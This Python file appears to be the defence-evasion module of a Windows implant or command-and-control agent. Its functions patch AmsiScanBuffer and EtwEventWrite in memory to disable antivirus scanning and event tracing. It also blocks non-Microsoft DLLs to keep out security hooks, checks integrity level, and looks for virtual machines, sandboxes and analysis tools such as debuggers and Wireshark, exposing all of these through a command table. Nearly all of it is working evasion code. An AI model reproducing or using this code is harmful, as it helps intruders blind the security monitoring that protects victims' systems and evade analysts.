import ctypes, os, sys, platform, subprocess, winreg

NAME = "evasion"
_HIDE = 0x08000000


def _patch(module, func, data):
    try:
        k32 = ctypes.windll.kernel32
        k32.GetModuleHandleW.restype = ctypes.c_void_p
        k32.LoadLibraryW.restype = ctypes.c_void_p
        k32.GetProcAddress.restype = ctypes.c_void_p
        k32.GetProcAddress.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
        k32.VirtualProtect.argtypes = [ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint32)]
        h = k32.GetModuleHandleW(module) or k32.LoadLibraryW(module)
        if not h:
            return False
        addr = k32.GetProcAddress(h, func)
        if not addr:
            return False
        old = ctypes.c_uint32()
        if not k32.VirtualProtect(addr, len(data), 0x40, ctypes.byref(old)):
            return False
        ctypes.memmove(addr, data, len(data))
        k32.VirtualProtect(addr, len(data), old.value, ctypes.byref(old))
        return True
    except Exception:
        return False


def amsi(args=None):
    ok = _patch("amsi.dll", b"AmsiScanBuffer", b"\xB8\x57\x00\x07\x80\xC3")
    return "[+] AMSI patched (AmsiScanBuffer -> AMSI_RESULT_NOT_DETECTED)" if ok else "[!] AMSI patch failed"


def etw(args=None):
    ok = _patch("ntdll.dll", b"EtwEventWrite", b"\x33\xC0\xC3")
    return "[+] ETW patched (EtwEventWrite -> xor eax,eax; ret)" if ok else "[!] ETW patch failed"


def blockdlls(args=None):
    try:
        k32 = ctypes.WinDLL("kernel32", use_last_error=True)

        class POLICY(ctypes.Structure):
            _fields_ = [("Flags", ctypes.c_uint32)]

        pol = POLICY(0x00000001)  # PROCESS_MITIGATION_BINARY_SIGNATURE_POLICY.MicrosoftSignedOnly
        k32.SetProcessMitigationPolicy.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_size_t]
        k32.SetProcessMitigationPolicy.restype = ctypes.c_bool
        rc = k32.SetProcessMitigationPolicy(8, ctypes.byref(pol), ctypes.sizeof(pol))
        if rc:
            return "[+] non-Microsoft DLLs blocked in this process"
        return f"[!] failed ({ctypes.get_last_error()})"
    except Exception as e:
        return f"[!] {e}"


def _reg_exists(root, path):
    try:
        winreg.OpenKey(root, path)
        return True
    except Exception:
        return False


_VM_KEYS = [
    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\VBoxGuest", "VirtualBox guest service"),
    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\vmci", "VMware vmci"),
    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\VMTools", "VMware Tools"),
    (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Oracle\VirtualBox Guest Additions", "VirtualBox additions"),
    (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\VMware, Inc.\VMware Tools", "VMware Tools registry"),
    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\vmicheartbeat", "Hyper-V guest service"),
    (winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Services\qemu-ga", "QEMU guest agent"),
]
_VM_PROCS = ("vboxservice.exe", "vboxtray.exe", "vmtoolsd.exe", "vmwaretray.exe", "vmwareuser.exe",
             "qemu-ga.exe", "prl_tools.exe", "vmusrvc.exe")
_VM_WORDS = ("vmware", "virtualbox", "vbox", "qemu", "xen", "innotek", "parallels", "virtual machine")


def _reg_text(path, names):
    out = []
    try:
        k = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, path)
        try:
            for name in names:
                try:
                    out.append(str(winreg.QueryValueEx(k, name)[0]))
                except OSError:
                    pass
        finally:
            winreg.CloseKey(k)
    except Exception:
        pass
    return out


def vm_indicators():
    hits = []
    for root, path, label in _VM_KEYS:
        if _reg_exists(root, path):
            hits.append(label)
    for text in _reg_text(r"HARDWARE\DESCRIPTION\System\BIOS",
                          ("SystemManufacturer", "SystemProductName", "BaseBoardManufacturer", "BIOSVendor")):
        low = text.lower()
        if any(w in low for w in _VM_WORDS):
            hits.append(f"BIOS: {text}")
            break
    for text in _reg_text(r"SYSTEM\CurrentControlSet\Services\Disk\Enum", ("0",)):
        low = text.lower()
        if any(w in low for w in ("vmware", "vbox", "qemu", "virtual", "xen")):
            hits.append(f"disk: {text}")
    try:
        out = subprocess.run(["tasklist", "/FO", "CSV", "/NH"], capture_output=True, timeout=15, creationflags=_HIDE).stdout.decode("utf-8", "replace").lower()
        for proc in _VM_PROCS:
            if proc in out:
                hits.append(f"process: {proc}")
    except Exception:
        pass
    return hits


def detect_vm():
    """Check for VM-related processes via WMI (tasklist fallback when wmic is missing)."""
    out = ""
    try:
        out = subprocess.run(["wmic", "process", "get", "name"], capture_output=True, text=True,
                             creationflags=_HIDE, timeout=15).stdout or ""
    except Exception:
        out = ""
    if not out.strip():
        try:
            out = subprocess.run(["tasklist", "/FO", "CSV", "/NH"], capture_output=True, text=True,
                                 creationflags=_HIDE, timeout=15).stdout or ""
        except Exception:
            return False
    vm_processes = ["vmtoolsd.exe", "vmwareuser.exe", "vboxservice.exe"]
    return any(p in out.lower() for p in vm_processes)


def is_vm(args=None):
    try:
        return bool(detect_vm())
    except Exception:
        return False


def sandbox(args=None):
    hits = []
    try:
        h = ctypes.windll.kernel32.GetModuleHandleW("SbieDll.dll")
        if h:
            hits.append("SbieDll.dll loaded (Sandboxie)")
    except Exception:
        pass
    hits.extend(vm_indicators())
    try:
        with open(os.path.join(os.environ.get("SystemRoot", r"C:\Windows"), "System32", "drivers", "etc", "hosts"), "r", errors="ignore") as f:
            hosts = f.read()
        for kw in ("sandboxie", "inetsim", "fakenet"):
            if kw in hosts.lower():
                hits.append(f"hosts entry: {kw}")
    except Exception:
        pass
    try:
        out = subprocess.run(["tasklist", "/FO", "CSV", "/NH"], capture_output=True, timeout=15, creationflags=_HIDE).stdout.decode("utf-8", "replace").lower()
        for proc in ("wireshark.exe", "procmon", "x64dbg", "ollydbg", "ida64", "fiddler", "httpdebugger"):
            if proc in out:
                hits.append(f"process: {proc}")
    except Exception:
        pass
    try:
        uname = os.environ.get("USERNAME", "").lower()
        if uname in ("sandbox", "malware", "virus", "sandboxie"):
            hits.append(f"username: {uname}")
        comp = os.environ.get("COMPUTERNAME", "").lower()
        if any(k in comp for k in ("sandbox", "malware", "sandboxie", "vm-", "virtual")):
            hits.append(f"hostname: {comp}")
        if os.environ.get("SANDBOXIE") or os.path.exists(r"C:\analysis"):
            hits.append("analysis environment markers")
    except Exception:
        pass
    if hits:
        return "[!] sandbox indicators:\n" + "\n".join(" - " + h for h in hits)
    return "[+] no obvious sandbox indicators"


def integrity(args=None):
    try:
        out = subprocess.run(["whoami", "/groups"], capture_output=True, timeout=15, creationflags=_HIDE).stdout.decode("utf-8", "replace")
        table = [("S-1-16-16384", "System"), ("S-1-16-12288", "High"), ("S-1-16-8192", "Medium"), ("S-1-16-4096", "Low")]
        level = next((name for sid, name in table if sid in out), "Untrusted")
        return f"[+] integrity level: {level}"
    except Exception as e:
        return f"[!] {e}"


COMMANDS = {"amsi": amsi, "etw": etw, "blockdlls": blockdlls, "sandbox": sandbox, "integrity": integrity}
